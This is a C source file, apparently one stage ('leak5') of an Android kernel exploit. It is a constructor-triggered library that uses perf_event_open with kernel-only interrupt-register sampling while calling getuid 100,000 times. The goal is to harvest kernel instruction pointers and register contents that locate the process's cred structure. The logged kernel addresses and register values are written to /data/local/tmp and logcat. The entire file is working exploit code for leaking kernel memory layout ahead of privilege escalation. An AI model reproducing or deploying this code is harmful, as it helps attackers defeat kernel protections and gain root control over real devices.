/* leak5: 分块 drain 的寄存器采样，专找 sys_getuid 里 cred 所在的指令点 */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <sys/syscall.h>
#include <sys/mman.h>
#include <linux/perf_event.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdarg.h>
#include <dlfcn.h>

#define NREG 32
#define MAXU 400
#define RING_PAGES 256

static FILE *logfp = NULL;
static int (*p_logprint)(int, const char *, const char *, ...) = 0;
static struct perf_event_mmap_page *meta = NULL;
static char *data = NULL;
static size_t dsz = 0;

static struct { uint64_t ip; uint64_t r[NREG]; } uq[MAXU];
static int nuq = 0;

static void logf_(const char *fmt, ...) {
  va_list ap; va_start(ap, fmt);
  if (logfp) { vfprintf(logfp, fmt, ap); }
  va_end(ap);
}
static void logb(const char *fmt, ...) {
  char b[400]; va_list ap; va_start(ap, fmt); vsnprintf(b, sizeof b, fmt, ap); va_end(ap);
  if (p_logprint) p_logprint(4, "leak5", "%s", b);
}

static int open_perf(void) {
  struct perf_event_attr pe; memset(&pe, 0, sizeof pe);
  pe.type = PERF_TYPE_SOFTWARE; pe.size = sizeof pe;
  pe.config = PERF_COUNT_SW_CPU_CLOCK;
  pe.sample_period = 20000;
  pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
  pe.sample_regs_intr = 0xffffffffULL;
  pe.exclude_user = 1; pe.wakeup_events = 1;
  int fd = syscall(SYS_perf_event_open, &pe, 0, -1, -1, 0);
  if (fd < 0) { logb("open errno=%d", errno); return -1; }
  size_t pg = 4096; dsz = (size_t)pg * RING_PAGES;
  char *base = mmap(NULL, pg + dsz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  if (base == MAP_FAILED) { close(fd); return -1; }
  meta = (void *)base; data = base + pg;
  return 0;
}

static void rec_copy(char *dst, unsigned long tail, unsigned sz) {
  unsigned long off = tail % dsz;
  if (off + sz <= dsz) memcpy(dst, data + off, sz);
  else { unsigned long n = dsz - off; memcpy(dst, data + off, n); memcpy(dst + n, data, sz - n); }
}

static int drain(void) {
  static char tmp[1024];
  __sync_synchronize();
  unsigned long head = meta->data_head, tail = meta->data_tail;
  int newc = 0;
  while (tail < head) {
    struct perf_event_header h;
    rec_copy((char *)&h, tail, sizeof h);
    if (h.size < sizeof h || h.size > sizeof tmp) break;
    if (h.type == PERF_RECORD_SAMPLE) {
      rec_copy(tmp, tail, h.size);
      uint64_t ip = *(uint64_t *)(tmp + sizeof h);
      uint64_t *r = (uint64_t *)(tmp + sizeof h + 8); /* r[0]=abi, r[1]=x0 ... */
      int i;
      for (i = 0; i < nuq; i++) if (uq[i].ip == ip) break;
      if (i == nuq && nuq < MAXU) {
        uq[i].ip = ip; memcpy(uq[i].r, r, sizeof uq[i].r); nuq++; newc++;
        logf_("ip=%016lx", ip);
        for (int k = 0; k < NREG; k++) logf_(" %02d=%016lx", k, uq[i].r[k]);
        logf_("\n");
      }
    }
    tail += h.size;
  }
  meta->data_tail = head;
  return newc;
}

static void run_chunks(long chunks, long per, long nr) {
  for (long c = 0; c < chunks; c++) {
    for (long i = 0; i < per; i++) syscall(nr);
    drain();
  }
}

__attribute__((constructor))
static void main_(void) {
  void *h = dlopen("liblog.so", RTLD_NOW);
  if (h) p_logprint = (int (*)(int, const char *, const char *, ...))dlsym(h, "__android_log_print");
  logfp = fopen("/data/local/tmp/leak5.log", "w");
  logb("start pid=%d", getpid());
  if (open_perf() < 0) return;

  /* getuid: 200 块 x 500 次 = 10 万次 */
  run_chunks(200, 500, SYS_getuid);
  logb("getuid done unique=%d", nuq);
  logf_("# unique=%d\n", nuq);
  fflush(logfp); fsync(fileno(logfp));
}
